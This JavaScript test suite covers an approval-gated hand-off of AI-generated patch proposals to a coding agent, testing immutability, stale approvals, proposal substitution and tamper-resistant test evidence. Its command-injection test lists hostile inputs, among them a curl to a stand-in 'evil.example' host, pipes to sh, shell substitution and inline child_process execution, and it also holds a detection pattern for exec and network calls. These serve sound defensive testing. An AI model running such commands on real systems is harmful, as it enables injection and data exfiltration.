'use strict';
/* DB-5.9 (Phase 1): the controlled hand-off of a structurally checked proposal to the native coding agent. Real registry, real workspace guard, real mock runs,
 * real files on a real disk. The "native agent" is played by the test writing files exactly where its review would. */
const fs = require('fs');
const os = require('os');
const path = require('path');
const workspace = require('../electron/lib/workspace');
const { tmp, rm, makeStudio } = require('./modelstudio-common');
const { createIsolation } = require('../electron/lib/dual-brain/isolation');
const { validateCommand, touchesExecConfig } = require('../electron/lib/dual-brain/test-commands');

module.exports = async function (t) {
  const base = tmp('db59-'); const prevRoot = workspace.getRoot(); const open = []; let n = 0;
  try {
    /* ---------- a fresh world per scenario: project folder, registry, controller ---------- */
    async function world(o) {
      o = o || {}; const dir = path.join(base, 'w' + (++n)); const proj = path.join(dir, 'project'); fs.mkdirSync(path.join(proj, 'src'), { recursive: true });
      fs.writeFileSync(path.join(proj, 'src', 'a.js'), 'module.exports = 1;\n');
      if (o.packageJson !== false) fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'p', scripts: { test: 'node --test' } }));
      workspace.setRoot(proj);
      const st = { answer: true, dialogs: [], hook: null, now: Date.now() };
      const ms = makeStudio(dir, { confirm: async (opts) => { st.dialogs.push(opts); if (st.hook) { const h = st.hook; st.hook = null; h(); } return st.answer; } }); ms.internal.ensure(); open.push(ms);
      let on = true; let hon = o.handoff !== false; const ledger = o.ledger || null;
      const D = require('../electron/lib/dual-brain').create({ modelStudio: ms, flag: { get: () => on, set: (v) => { on = v; } }, handoffFlag: { get: () => hon, set: (v) => { hon = v; } }, workspace, env: o.env || {}, clock: () => st.now,
        isolation: o.isolation ? createIsolation({ probe: o.isolation }) : undefined, execLedger: ledger });
      return { dir, proj, st, ms, D, db: ms.internal.ensure().db, setHandoff: (v) => { hon = v; } };
    }
    async function proposal(w, acceptance, goal) {
      const r = w.D.createRun({ title: 'T', goal: goal || 'Create the files', acceptance }); await w.D.approveRun(r.runId, 'granted'); w.D.startRun(r.runId); await w.D.internal.awaitRun(r.runId);
      const run = w.D.run(r.runId).run; const patches = run.artifacts.filter((a) => a.kind === 'patch_proposal');
      return { run, runId: r.runId, patches, last: patches[patches.length - 1], first: patches[0], plan: run.artifacts.find((a) => a.kind === 'plan') };
    }
    const ACC1 = [{ path: 'src/h9.txt', mustContain: 'hello' }];
    const ACC2 = [{ path: 'src/h9.txt', mustContain: 'hello' }, { path: 'src/h10.txt', mustContain: 'world' }];
    const code = async (fn) => { try { await fn(); return 'NO_ERROR'; } catch (e) { return e.code || 'ERROR'; } };
    const applyAll = (w, changes) => { for (const c of changes) { const f = path.join(w.proj, c.target); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, c.content); } };

    /* ================= off by default ================= */
    {
      const w = await world({ handoff: false }); const p = await proposal(w, ACC1);
      t.ok('the hand-off is OFF by default: status says so and every hand-off call is refused', w.D.status().handoffEnabled === false && await code(() => w.D.handoffPrepare({ artifactId: p.last.artifact_id })) === 'HANDOFF_DISABLED' && await code(() => w.D.handoffs()) === 'HANDOFF_DISABLED');
      const w2 = await world({ handoff: false, env: { CODESOVEREIGN_DUALBRAIN: '1' } });
      t.ok('the environment cannot turn it on (it can turn Dual-Brain itself on, not this)', w2.D.status().handoffEnabled === false);
      t.ok('turning it on is an explicit, audited act that needs Dual-Brain on', w.D.setHandoffEnabled(true).enabled === true && w.db.all("SELECT action FROM audit_events WHERE action = 'dual.handoff.flag'").length === 1);
    }

    /* ================= what may be handed off ================= */
    {
      const w = await world(); const p = await proposal(w, ACC1);
      t.equal('a plan cannot be handed off', await code(() => w.D.handoffPrepare({ artifactId: p.plan.artifact_id })), 'NOT_A_PATCH');
      t.equal('an unknown artifact is refused', await code(() => w.D.handoffPrepare({ artifactId: 'dart_0000000000000000' })), 'NO_SUCH_ARTIFACT');
      const bad = await proposal(w, ACC1, 'Do it [mock:always-bad]');
      t.ok('a run that never passed the structural check has nothing to hand off', bad.run.status === 'failed' && await code(() => w.D.handoffPrepare({ artifactId: bad.last.artifact_id })) === 'NOT_CHECKED');
      const rep = await proposal(w, ACC1, 'Do it [mock:bad-first]');
      t.ok('only the LATEST proposal of a run that passed can be handed off (an earlier, failed attempt cannot)', rep.run.status === 'verified' && rep.patches.length === 2 && await code(() => w.D.handoffPrepare({ artifactId: rep.first.artifact_id })) === 'NOT_CHECKED' && (await w.D.handoffPrepare({ artifactId: rep.last.artifact_id })).status === 'prepared');
      let direct = null; try { w.db.run("INSERT INTO dual_handoffs(handoff_id, run_id, artifact_id, proposal_sha256, handoff_hash, files_json, commands_json, base_json, status, take_count, created_at) VALUES ('dhand_0000000000000001', ?, ?, ?, ?, '[]', '[]', '{}', 'prepared', 0, 'x')", bad.runId, bad.last.artifact_id, 'a'.repeat(64), 'b'.repeat(64)); } catch (e) { direct = e.message; }
      t.ok('the database itself refuses a hand-off row for a proposal that did not pass (the rule does not live only in code)', /only a patch proposal that passed the structural check/.test(direct || ''));
    }

    /* ================= prepare: an immutable snapshot ================= */
    let W; let P; let H;
    {
      W = await world(); P = await proposal(W, ACC2); H = await W.D.handoffPrepare({ artifactId: P.last.artifact_id });
      t.ok('prepare snapshots the exact files (name, op, size, hash) and the proposal hash, derives the approved command from the project\'s own test script, and states the isolation truth', H.changes.length === 2 && H.changes.every((c) => /^[0-9a-f]{16}$/.test(c.sha256) && c.bytes > 0 && c.op === 'create') && JSON.stringify(H.commands) === '[["npm","test"]]' && H.isolation.verified === false && /no OS-level isolation/.test(H.isolation.reason) && /^[0-9a-f]{16}$/.test(H.proposalSha256) && H.status === 'prepared');
      const w2 = await world({ packageJson: false }); const p2 = await proposal(w2, ACC1);
      t.deepEqual('a project with no test script gets no command (nothing is guessed)', (await w2.D.handoffPrepare({ artifactId: p2.last.artifact_id })).commands, []);
      const row = W.db.get('SELECT * FROM dual_handoffs WHERE handoff_id = ?', H.handoffId);
      const tamper = (col, val) => { try { W.db.run('UPDATE dual_handoffs SET ' + col + ' = ? WHERE handoff_id = ?', val, H.handoffId); return 'CHANGED'; } catch (e) { return /fixed once it is prepared/.test(e.message) ? 'REFUSED' : e.message; } };
      t.ok('what is approved is immutable in the database: the proposal hash, the files, the commands, the base state and the binding hash cannot be updated', ['proposal_sha256', 'files_json', 'commands_json', 'base_json', 'handoff_hash', 'artifact_id'].every((c) => tamper(c, c === 'artifact_id' ? P.plan.artifact_id : 'x'.repeat(64)) === 'REFUSED'));
      let del = ''; try { W.db.run('DELETE FROM dual_handoffs WHERE handoff_id = ?', H.handoffId); } catch (e) { del = e.message; }
      let skip = ''; try { W.db.run("UPDATE dual_handoffs SET status = 'handed_off' WHERE handoff_id = ?", H.handoffId); } catch (e) { skip = e.message; }
      t.ok('rows are kept (no delete) and the flow cannot be skipped (prepared cannot jump to handed_off without approval)', /kept for audit/.test(del) && /illegal hand-off transition/.test(skip) && row.status === 'prepared');
      t.ok('the preview carries no absolute path and no file content', !JSON.stringify(H).includes(W.dir) && !JSON.stringify(H).includes('implemented'));
    }
    /* ---------- command injection: the commands are words, from a short list ---------- */
    {
      const w = await world(); const p = await proposal(w, ACC1); const before = w.db.get('SELECT COUNT(*) n FROM dual_handoffs').n;
      const evil = [['npm', 'test', '&&', 'curl', 'http://evil.example'], ['npm', 'test;', 'calc'], ['npm', 'test', '|', 'sh'], ['npm', 'test', '$(whoami)'], ['npm', 'test', '`id`'], ['node', '-e', 'require("child_process").exec("calc")'], ['node', '--eval', '1'], ['node', '--test', '--require', 'evil.js'], ['node', '--test', '../outside.test.js'], ['node', '--test', '/abs/x.test.js'], ['node', '--test', 'C:/x.test.js'], ['npm', 'install'], ['npm', 'run', 'build'], ['npm', 'test', '--', '--rm'], ['npx', 'jest'], ['powershell', '-c', 'x'], ['cmd', '/c', 'x'], ['python', '-c', 'import os'], ['python', '-m', 'pytest', '--co;x'], ['git', 'push'], ['npm'], 'npm test', ['npm', 'test\nrm'], ['npm', 'test', 'x'.repeat(200)], [], ['npm', 'ｔｅｓｔ']];
      const codes = []; for (const c of evil) codes.push(await code(() => w.D.handoffPrepare({ artifactId: p.last.artifact_id, commands: [c] })));
      t.ok('command injection: ' + evil.length + ' hostile or unlisted commands (shell operators, substitution, inline code, requires, traversal, absolute paths, installs, other programs, a string instead of words, fullwidth letters) are all refused; none is stored', codes.every((c) => c !== 'NO_ERROR') && w.db.get('SELECT COUNT(*) n FROM dual_handoffs').n === before, codes.join());
      const ok = await w.D.handoffPrepare({ artifactId: p.last.artifact_id, commands: [['node', '--test', 'test/a.test.js'], ['python', '-m', 'pytest', 'tests']] });
      t.ok('the allowed forms pass exactly as written, and nothing is rewritten', JSON.stringify(ok.commands) === '[["node","--test","test/a.test.js"],["python","-m","pytest","tests"]]');
      t.equal('at most 4 commands', await code(() => w.D.handoffPrepare({ artifactId: p.last.artifact_id, commands: [['npm', 'test'], ['npm', 'test'], ['npm', 'test'], ['npm', 'test'], ['npm', 'test']] })), 'BAD_COMMAND');
      t.ok('a patch proposal has no field for a command: the model cannot propose one (a command field is a security violation, DB-5.4)', require('../electron/lib/dual-brain/contracts').policyScan({ files: [], command: 'x' }).length > 0 && !('command' in require('../electron/lib/dual-brain/contracts').SCHEMAS.patchProposal.properties));
      t.ok('the same validator is used on the exact words the dialog will show', validateCommand(['npm', 'test']).ok && !validateCommand(['npm', 'test', ';']).ok);
      t.deepEqual('a proposal that edits what the tests execute is flagged (package.json, .npmrc, jest/pytest config, CI files ...)', touchesExecConfig(['src/a.js', 'package.json', 'sub/.npmrc', 'conftest.py', '.github/workflows/x.yml', 'Makefile', 'jest.config.js']), ['package.json', 'sub/.npmrc', 'conftest.py', '.github/workflows/x.yml', 'Makefile', 'jest.config.js']);
    }

    /* ================= approval: a native dialog with the exact words ================= */
    {
      const w = await world(); const p = await proposal(w, ACC2); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); w.st.dialogs.length = 0;
      w.st.answer = false; const d1 = await w.D.handoffApprove(h.handoffId, 'granted');
      const txt = JSON.stringify(w.st.dialogs[0] || {});
      t.ok('the native dialog names the exact files (op, name, bytes, hash), the exact test command, that the proposal passed only a STRUCTURAL check, that tests will NOT run (no isolation), and the 30 minute limit', /CREATE src\/h9\.txt/.test(txt) && /CREATE src\/h10\.txt/.test(txt) && /sha256 [0-9a-f]{12}/.test(txt) && /EXACT TEST COMMANDS: npm test/.test(txt) && /STRUCTURAL check/.test(txt) && /TESTS WILL NOT RUN/.test(txt) && /30 minutes/.test(txt) && /Approve Dual-Brain request/.test(txt) && !txt.includes(w.dir));
      t.ok('a declined dialog changes nothing: the hand-off stays prepared and nothing can be taken', d1.decided === 'declined' && w.D.handoff(h.handoffId).status === 'prepared' && await code(() => w.D.handoffTake(h.handoffId)) === 'NOT_APPROVED');
      t.equal('"denied" from the page is a denial, not an approval', (await w.D.handoffApprove(h.handoffId, 'denied')).decided, 'denied');
      w.st.answer = true; const d2 = await w.D.handoffApprove(h.handoffId, 'granted');
      t.ok('a granted dialog approves exactly this hand-off for 30 minutes', d2.decided === 'granted' && w.D.handoff(h.handoffId).status === 'approved' && Date.parse(d2.expiresAt) - w.st.now > 29 * 60000 && Date.parse(d2.expiresAt) - w.st.now <= 30 * 60000 + 1000);
      t.equal('an approval is single-use: approving again is refused', await code(() => w.D.handoffApprove(h.handoffId, 'granted')), 'ILLEGAL_STATE');
      const ap = w.db.get("SELECT state, consumed_job_id, params_json FROM approvals WHERE action = 'dual_handoff' AND state = 'granted'"); const hh = w.db.get('SELECT handoff_hash h FROM dual_handoffs WHERE handoff_id = ?', h.handoffId).h;
      t.ok('the approval is bound to the hand-off hash (its parameters carry the full hash, so any change to files or commands is a different approval) and was consumed by this hand-off alone', ap.state === 'granted' && ap.consumed_job_id === h.handoffId && ap.params_json.includes(hh));
    }
    /* ---------- stale approval ---------- */
    {
      const w = await world(); const p = await proposal(w, ACC1); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id });
      w.st.dialogs.length = 0; fs.writeFileSync(path.join(w.proj, 'src', 'h9.txt'), 'someone made this file');
      t.ok('STALE: a target file appeared between prepare and approve: approval is refused, no dialog is even shown', await code(() => w.D.handoffApprove(h.handoffId, 'granted')) === 'STALE_APPROVAL' && w.st.dialogs.length === 0 && w.D.handoff(h.handoffId).status === 'prepared');
      fs.unlinkSync(path.join(w.proj, 'src', 'h9.txt'));
      const h2 = await w.D.handoffPrepare({ artifactId: p.last.artifact_id });
      w.st.hook = () => fs.writeFileSync(path.join(w.proj, 'src', 'h9.txt'), 'changed while the dialog was open');
      t.ok('STALE: the project changes while the dialog is open: the grant is not honoured (a second look after the dialog)', await code(() => w.D.handoffApprove(h2.handoffId, 'granted')) === 'STALE_APPROVAL' && w.D.handoff(h2.handoffId).status === 'prepared');
      fs.unlinkSync(path.join(w.proj, 'src', 'h9.txt'));
      const h3 = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h3.handoffId, 'granted');
      fs.writeFileSync(path.join(w.proj, 'src', 'h9.txt'), 'changed after approval');
      t.ok('STALE: a target changed AFTER approval: the content is not released', await code(() => w.D.handoffTake(h3.handoffId)) === 'STALE_APPROVAL' && w.D.handoff(h3.handoffId).takeCount === 0);
      fs.unlinkSync(path.join(w.proj, 'src', 'h9.txt'));
      t.equal('...and once the files are as approved again it can be taken (the approval was never spent)', (await w.D.handoffTake(h3.handoffId)).changes.length, 1);
      const h4 = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h4.handoffId, 'granted'); w.st.now += 31 * 60000;
      t.ok('EXPIRED: after 30 minutes the approval is dead; take refuses and the state says expired', await code(() => w.D.handoffTake(h4.handoffId)) === 'EXPIRED' && w.D.handoff(h4.handoffId).status === 'expired');
      t.equal('an expired hand-off cannot be revived or approved again', await code(() => w.D.handoffApprove(h4.handoffId, 'granted')), 'ILLEGAL_STATE');
    }
    /* ---------- proposal substitution ---------- */
    {
      const w = await world(); const p = await proposal(w, ACC1); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h.handoffId, 'granted');
      const art = w.db.get('SELECT * FROM dual_artifacts WHERE artifact_id = ?', p.last.artifact_id); const abs = w.ms.internal.ensure().store.abs(art.rel);
      const original = fs.readFileSync(abs, 'utf8');
      fs.chmodSync(abs, 0o666); fs.writeFileSync(abs, original.replace('implemented hello', 'implemented EVIL'));
      const c1 = await code(() => w.D.handoffTake(h.handoffId));
      t.ok('SUBSTITUTION: the stored proposal bytes were swapped on disk: nothing is released (the store verifies the hash)', ['INTEGRITY', 'PROPOSAL_CHANGED'].includes(c1) && w.D.handoff(h.handoffId).takeCount === 0, c1);
      fs.writeFileSync(abs, original);
      const w2 = await world(); const p2 = await proposal(w2, ACC1); const q = await proposal(w2, [{ path: 'src/other9.txt', mustContain: 'hello' }]);
      const h2 = await w2.D.handoffPrepare({ artifactId: p2.last.artifact_id }); await w2.D.handoffApprove(h2.handoffId, 'granted');
      let repoint = ''; try { w2.db.run('UPDATE dual_artifacts SET sha256 = ? WHERE artifact_id = ?', q.last.sha256 || 'f'.repeat(64), p2.last.artifact_id); } catch (e) { repoint = e.message; }
      t.ok('SUBSTITUTION: the artifact row cannot be re-pointed at another proposal\'s hash (the registry refuses), so an approved hand-off keeps naming exactly one proposal', /artifacts are immutable/.test(repoint) && (await w2.D.handoffTake(h2.handoffId)).changes[0].target === 'src/h9.txt');
      const w3 = await world(); const p3 = await proposal(w3, ACC1); const h3 = await w3.D.handoffPrepare({ artifactId: p3.last.artifact_id }); await w3.D.handoffApprove(h3.handoffId, 'granted');
      let raw = ''; try { w3.db.run("UPDATE dual_handoffs SET files_json = '[]' WHERE handoff_id = ?", h3.handoffId); } catch (e) { raw = e.message; }
      t.ok('SUBSTITUTION: the approved file list cannot be edited in the database either', /fixed once it is prepared/.test(raw));
      t.equal('a hand-off created for one proposal cannot be taken with another proposal\'s id (take carries only the hand-off id; the content always comes from the approved artifact)', (await w3.D.handoffTake(h3.handoffId)).changes[0].target, 'src/h9.txt');
    }

    /* ================= take: the approved content, once verified, to the native agent ================= */
    {
      const w = await world(); const p = await proposal(w, ACC2); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h.handoffId, 'granted');
      const tk = await w.D.handoffTake(h.handoffId); const art = w.D.artifact(p.last.artifact_id).artifact.content.changes;
      t.ok('take returns exactly the approved changes (target, op, content) and nothing else; the state becomes handed_off', tk.changes.length === 2 && tk.changes.every((c, i) => c.target === art[i].target && c.op === art[i].op && c.content === art[i].content) && w.D.handoff(h.handoffId).status === 'handed_off');
      t.ok('the answer carries no absolute path and no command', !JSON.stringify(tk).includes(w.dir) && !/"commands"/.test(JSON.stringify(tk)));
      await w.D.handoffTake(h.handoffId); await w.D.handoffTake(h.handoffId);
      t.equal('the content can be handed over at most 3 times', await code(() => w.D.handoffTake(h.handoffId)), 'TAKEN');
      t.ok('every take is audited by hash and count, never by content', w.db.all("SELECT detail_json FROM audit_events WHERE action = 'dual.handoff.take'").length === 3 && !w.db.all("SELECT detail_json FROM audit_events WHERE action LIKE 'dual.handoff.%'").some((e) => /implemented/.test(e.detail_json)) && w.ms.internal.ensure().audit.verify().ok);
    }

    /* ================= assess: the disk decides what may be said ================= */
    {
      const w = await world(); const p = await proposal(w, ACC2); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h.handoffId, 'granted'); const tk = await w.D.handoffTake(h.handoffId);
      const a0 = w.D.handoffAssess(h.handoffId);
      t.ok('before anything is written: not applied, nothing tested, never verified', a0.application === 'not_applied' && a0.tests.state === 'not_tested' && a0.verified === false && a0.labelCode === 'not_applied' && a0.changes.every((c) => c.state === 'not_applied'));
      applyAll(w, tk.changes.slice(0, 1));
      const a1 = w.D.handoffAssess(h.handoffId);
      t.ok('PARTIAL application (one of two files written): reported as partially applied, not applied-as-a-whole, not tested', a1.application === 'partially_applied' && a1.labelCode === 'partially_applied' && /PARTIALLY/.test(a1.label) && a1.verified === false && a1.changes.map((c) => c.state).join() === 'applied,not_applied');
      fs.writeFileSync(path.join(w.proj, tk.changes[1].target), tk.changes[1].content + '// edited by the reviewer\n');
      const a2 = w.D.handoffAssess(h.handoffId);
      t.ok('a hunk edited during review (the file differs from what was approved) is NOT "applied exactly": partially applied, the file is marked differs', a2.application === 'partially_applied' && a2.changes[1].state === 'differs' && a2.verified === false);
      fs.writeFileSync(path.join(w.proj, tk.changes[1].target), tk.changes[1].content);
      const a3 = w.D.handoffAssess(h.handoffId);
      t.ok('applied exactly (both files byte-identical to the approval): "Changes applied"; the approved test command did NOT run because no verified isolation exists: EXECUTION BLOCKED, with the reason', a3.application === 'applied' && a3.tests.state === 'blocked' && a3.tests.code === 'NO_VERIFIED_ISOLATION' && /no OS-level isolation/.test(a3.tests.reason) && a3.labelCode === 'applied_blocked' && /Tests did NOT run: execution blocked/.test(a3.label) && a3.verified === false);
      t.ok('the word "verified" appears nowhere in this result (label, reasons, states)', !/verified/i.test(a3.label + a3.tests.reason + JSON.stringify(a3.tests.commands) + a3.labelCode));
      fs.writeFileSync(path.join(w.proj, tk.changes[0].target), 'changed after applying');
      const a4 = w.D.handoffAssess(h.handoffId);
      t.ok('a file changed after it was applied: no longer "applied"; the earlier result does not survive', a4.application !== 'applied' && a4.verified === false && a4.changes[0].state === 'differs');
      fs.unlinkSync(path.join(w.proj, tk.changes[0].target)); fs.unlinkSync(path.join(w.proj, tk.changes[1].target));
      t.equal('both files removed again: back to not applied', w.D.handoffAssess(h.handoffId).application, 'not_applied');
      fs.writeFileSync(path.join(w.proj, tk.changes[0].target), 'x'); fs.writeFileSync(path.join(w.proj, tk.changes[1].target), 'y');
      const a5 = w.D.handoffAssess(h.handoffId);
      t.ok('files that exist with other content (neither the base nor the approval): changed since approval, never applied', a5.application === 'changed_since_approval' && a5.labelCode === 'changed_since');
    }
    {
      const w = await world({ packageJson: false }); const p = await proposal(w, ACC1); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h.handoffId, 'granted'); const tk = await w.D.handoffTake(h.handoffId); applyAll(w, tk.changes);
      const a = w.D.handoffAssess(h.handoffId);
      t.ok('applied with NO approved test command: "NOT tested" (not "blocked", not "passed")', a.application === 'applied' && a.tests.state === 'not_tested' && a.tests.code === 'NO_COMMANDS' && a.labelCode === 'applied_not_tested' && /NOT tested/.test(a.label) && a.verified === false);
    }
    /* ---------- a proposal that rewrites what the tests run ---------- */
    {
      const w = await world({ isolation: () => ({ verified: true, kind: 'testbox' }) });
      const r = w.D.createRun({ title: 'T', goal: 'Change the test script', acceptance: [{ path: 'package.json', mustContain: 'hello' }] }); await w.D.approveRun(r.runId, 'granted'); w.D.startRun(r.runId); await w.D.internal.awaitRun(r.runId);
      const run = w.D.run(r.runId).run; const last = run.artifacts.filter((a) => a.kind === 'patch_proposal').pop();
      const check = w.D.checkProposal(last.artifact_id);
      if (check.clean) { const h = await w.D.handoffPrepare({ artifactId: last.artifact_id }); w.st.dialogs.length = 0; t.ok('a proposal that replaces package.json is flagged and the dialog warns that tests will not run from this hand-off', JSON.stringify(h.execConfigTouched) === '["package.json"]'); }
      else t.ok('a proposal that replaces an existing package.json is refused by the preflight (create over an existing file)', check.verdicts.some((v) => v.code === 'already_exists'));
    }
    {
      const w = await world({ packageJson: false, isolation: () => ({ verified: true, kind: 'testbox' }), ledger: { get: () => null } });
      const r = w.D.createRun({ title: 'T', goal: 'Add a config', acceptance: [{ path: 'conftest.py', mustContain: 'hello' }] }); await w.D.approveRun(r.runId, 'granted'); w.D.startRun(r.runId); await w.D.internal.awaitRun(r.runId);
      const last = w.D.run(r.runId).run.artifacts.filter((a) => a.kind === 'patch_proposal').pop(); const h = await w.D.handoffPrepare({ artifactId: last.artifact_id, commands: [['python', '-m', 'pytest']] }); await w.D.handoffApprove(h.handoffId, 'granted');
      const tk = await w.D.handoffTake(h.handoffId); applyAll(w, tk.changes); const a = w.D.handoffAssess(h.handoffId);
      t.ok('a proposal that adds conftest.py (code the tests would execute) is applied but its tests are BLOCKED even with a verified isolation: the tests would run code the proposal wrote', h.execConfigTouched.join() === 'conftest.py' && a.application === 'applied' && a.tests.state === 'blocked' && a.tests.code === 'EXEC_CONFIG_TOUCHED' && a.verified === false);
      t.equal('...and test results cannot be reported for it either', await code(() => w.D._reportTests(h.handoffId, ['x'])), 'EXEC_CONFIG_TOUCHED');
    }

    /* ================= misleading completion claims: the page has no way to make them ================= */
    {
      const ipc = require('../electron/lib/dual-brain/ipc'); const names = ipc.CHANNELS.join();
      t.ok('there is no channel (and no bridge method) that reports applied, tested, passed or verified: results are read from the disk by the main process; the test-report hook is not reachable from the page', !/report|result|verified|passed|applied|markDone|complete/i.test(names.replace(/dualbrain:handoffAssess/, '')) && ipc.CHANNELS.filter((c) => /handoff/i.test(c)).length === 8);
      const w = await world(); const p = await proposal(w, ACC1); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h.handoffId, 'granted'); await w.D.handoffTake(h.handoffId);
      const handler = ipc.makeHandler('handoffAssess', w.D);
      const lie = await handler({}, { handoffId: h.handoffId, application: 'applied', tests: { state: 'passed' }, verified: true });
      t.equal('a request that tries to supply a result is refused by the schema', lie.code, 'BAD_REQUEST');
      t.ok('assessing without applying anything stays "not applied", whatever else is claimed anywhere', (await handler({}, { handoffId: h.handoffId })).labelCode === 'not_applied');
      t.equal('with no execution ledger (this build) test results cannot be recorded at all', await code(() => w.D._reportTests(h.handoffId, ['run_1'])), 'NO_EXECUTION_EVIDENCE');
      const w9 = await world({ ledger: { get: () => ({ runId: 'r', argv: ['npm', 'test'], code: 0, isolated: true, revision: 'x' }) } }); const p9 = await proposal(w9, ACC1); const h9 = await w9.D.handoffPrepare({ artifactId: p9.last.artifact_id }); await w9.D.handoffApprove(h9.handoffId, 'granted'); await w9.D.handoffTake(h9.handoffId);
      t.equal('even with a ledger that claims an isolated, successful run, no verified isolation means no counted result', await code(() => w9.D._reportTests(h9.handoffId, ['r'])), 'NO_VERIFIED_ISOLATION');
    }
    /* ---------- with a verified isolation and an execution ledger (injected: this build has neither) ---------- */
    {
      const runs = {};
      const w = await world({ isolation: () => ({ verified: true, kind: 'testbox' }), ledger: { get: (id) => runs[id] || null } });
      const p = await proposal(w, ACC1); const h = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(h.handoffId, 'granted'); const tk = await w.D.handoffTake(h.handoffId);
      t.equal('reporting tests before the changes are applied is refused', await code(() => w.D._reportTests(h.handoffId, ['r1'])), 'NOT_APPLIED');
      applyAll(w, tk.changes); const rev = w.D._revision(h.handoffId);
      const run = (over) => Object.assign({ runId: 'r1', argv: ['npm', 'test'], code: 0, isolated: true, revision: rev }, over || {});
      const bad = [['no recorded run', {}, 'MISSING_EVIDENCE'], ['a different command', { r1: run({ argv: ['npm', 'run', 'test'] }) }, 'MISSING_EVIDENCE'], ['not made inside the isolation', { r1: run({ isolated: false }) }, 'NOT_ISOLATED'], ['against another revision', { r1: run({ revision: 'f'.repeat(64) }) }, 'WRONG_REVISION'], ['no exit code', { r1: run({ code: undefined }) }, 'MISSING_EVIDENCE']];
      for (const [label, ledgerMap, want] of bad) { Object.keys(runs).forEach((k) => delete runs[k]); Object.assign(runs, ledgerMap); t.equal('test evidence refused: ' + label, await code(() => w.D._reportTests(h.handoffId, ['r1'])), want); }
      Object.keys(runs).forEach((k) => delete runs[k]); runs.r1 = run(); runs.r2 = run({ runId: 'r2' });
      t.equal('test evidence refused: runs that were not approved are reported alongside', await code(() => w.D._reportTests(h.handoffId, ['r1', 'r2'])), 'MISSING_EVIDENCE');
      t.ok('after all that refusals nothing was recorded and nothing is verified', w.D.handoffAssess(h.handoffId).verified === false && w.db.get('SELECT tests_json t FROM dual_handoffs WHERE handoff_id = ?', h.handoffId).t === null);
      runs.r1 = run({ code: 1 }); delete runs.r2;
      const failed = w.D._reportTests(h.handoffId, ['r1']);
      t.ok('FAILED tests: the exit code 1 is recorded against this revision: "Tests FAILED", the command is shown as failed, never verified', failed.tests.state === 'failed' && failed.labelCode === 'tests_failed' && /Tests FAILED/.test(failed.label) && failed.tests.commands[0].state === 'failed' && failed.verified === false && failed.application === 'applied');
      runs.r1 = run({ code: 0 });
      const passed = w.D._reportTests(h.handoffId, ['r1']);
      t.ok('VERIFIED only now: applied exactly, every approved command ran in a verified isolation, exit code 0, against exactly this revision, and "verified" is allowed to appear', passed.verified === true && passed.labelCode === 'verified' && /^Verified:/.test(passed.label) && passed.tests.state === 'passed' && passed.sourceRevision === rev.slice(0, 16));
      fs.writeFileSync(path.join(w.proj, tk.changes[0].target), tk.changes[0].content + '// touched later\n');
      const after = w.D.handoffAssess(h.handoffId);
      t.ok('a change after the tests: the earlier pass does not carry over (not applied exactly any more, never verified)', after.verified === false && after.application !== 'applied');
      fs.writeFileSync(path.join(w.proj, tk.changes[0].target), tk.changes[0].content);
      const again = w.D.handoffAssess(h.handoffId);
      t.ok('restoring the exact bytes restores the exact revision and the old, correctly bound result (the binding is to content, not to time)', again.application === 'applied' && again.verified === true);
      const w2 = await world({ isolation: () => ({ verified: false, kind: 'x' }) });
      t.ok('an isolation probe that says anything but verified:true is treated as no isolation', w2.D.handoffs().handoffs.length === 0 && createIsolation({ probe: () => ({ verified: 'yes' }) }).status().verified === false && createIsolation({ probe: () => { throw new Error('x'); } }).status().verified === false && createIsolation().status().verified === false);
    }

    /* ================= cancellation ================= */
    {
      const w = await world(); const p = await proposal(w, ACC1);
      const a = await w.D.handoffPrepare({ artifactId: p.last.artifact_id });
      t.ok('cancel a prepared hand-off: it cannot be approved afterwards', w.D.handoffCancel(a.handoffId).status === 'cancelled' && await code(() => w.D.handoffApprove(a.handoffId, 'granted')) === 'ILLEGAL_STATE');
      const b = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(b.handoffId, 'granted'); w.D.handoffCancel(b.handoffId);
      t.ok('cancel after approval: the approved content can no longer be taken', await code(() => w.D.handoffTake(b.handoffId)) === 'NOT_APPROVED');
      const c = await w.D.handoffPrepare({ artifactId: p.last.artifact_id }); await w.D.handoffApprove(c.handoffId, 'granted'); const tk = await w.D.handoffTake(c.handoffId); w.D.handoffCancel(c.handoffId); applyAll(w, tk.changes);
      t.ok('cancel after hand-over: even if the changes were applied anyway, the cancelled hand-off reports nothing (no assessment, no label)', await code(() => w.D.handoffAssess(c.handoffId)) === 'NOT_APPROVED' && w.D.handoff(c.handoffId).status === 'cancelled');
      t.equal('cancelling twice is refused', await code(() => w.D.handoffCancel(c.handoffId)), 'ILLEGAL_STATE');
      t.ok('cancellations are audited', w.db.all("SELECT action FROM audit_events WHERE action = 'dual.handoff.cancel'").length === 3 && w.ms.internal.ensure().audit.verify().ok);
    }
    /* ---------- the hand-off module itself has no hands ---------- */
    {
      const src = fs.readFileSync(path.join(__dirname, '..', 'electron/lib/dual-brain/handoff.js'), 'utf8').replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
      t.ok('the hand-off module cannot write a file, run a command, open a connection or load a model: it only reads', !/\b(writeFile|writeFileSync|appendFile|mkdir|rm|rmSync|unlink|rename|copyFile|symlink|truncate|createWriteStream|chmod)\s*\(/.test(src) && !/child_process|\bspawn\(|\bexec\(|execFile|\bfork\(|require\(['"](?:https?|net|dns|tls|vm|electron)['"]\)|\beval\(|new Function\(|fetch\(/.test(src) && (src.match(/\bfs\.\w+/g) || []).every((x) => ['fs.lstatSync', 'fs.readFileSync'].includes(x)));
